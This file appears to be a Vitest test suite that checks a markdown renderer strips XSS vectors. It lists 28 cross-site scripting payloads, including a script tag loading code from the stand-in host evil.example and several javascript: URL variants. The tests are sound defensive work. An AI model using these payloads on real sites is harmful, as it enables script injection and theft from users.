import { describe, it, expect } from "vitest";
import { renderMarkdown } from "../src/index.js";

const payloads = [
  "<script>alert(1)</script>",
  "<script src='https://evil.example/x.js'></script>",
  "<img src=x onerror=alert(1)>",
  '<img src=x onerror="alert(1)">',
  "<svg onload=alert(1)>",
  "<svg><script>alert(1)</script></svg>",
  "<math><mtext><script>alert(1)</script></mtext></math>",
  '<a href="javascript:alert(1)">click</a>',
  '<a href="JAVASCRIPT:alert(1)">click</a>',
  '<a href="java\tscript:alert(1)">click</a>',
  '<a href="&#106;avascript:alert(1)">click</a>',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<iframe src="javascript:alert(1)"></iframe>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<object data="javascript:alert(1)"></object>',
  '<embed src="javascript:alert(1)">',
  '<base href="javascript:alert(1)">',
  '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
  '<link rel="stylesheet" href="javascript:alert(1)">',
  "<style>@import 'javascript:alert(1)';</style>",
  "<details ontoggle=alert(1) open>x</details>",
  "<input autofocus onfocus=alert(1)>",
  "<template><script>alert(1)</script></template>",
  '<form action="javascript:alert(1)"><input type=submit></form>',
  "<marquee onstart=alert(1)>",
  "<video><source onerror=alert(1)></video>",
  "<body onload=alert(1)>",
  '<div style="background:url(javascript:alert(1))">x</div>',
];

describe("XSS sanitisation (NF-02)", () => {
  for (const [i, payload] of payloads.entries()) {
    it(`neutralises payload ${i + 1}: ${payload.slice(0, 30)}`, () => {
      const { html } = renderMarkdown(payload);
      const lower = html.toLowerCase();
      expect(lower).not.toContain("<script");
      expect(html).not.toMatch(/\son\w+\s*=/i);
      expect(html).not.toMatch(/(href|src|action|data)\s*=\s*["']?\s*javascript:/i);
      expect(lower).not.toContain("<iframe");
      expect(lower).not.toContain("<object");
      expect(lower).not.toContain("<embed");
      expect(lower).not.toContain("<svg");
      expect(lower).not.toContain("<form");
      expect(lower).not.toContain("<base");
      expect(lower).not.toContain("<meta");
      expect(lower).not.toContain("<link");
      expect(lower).not.toContain("<style");
    });
  }
});
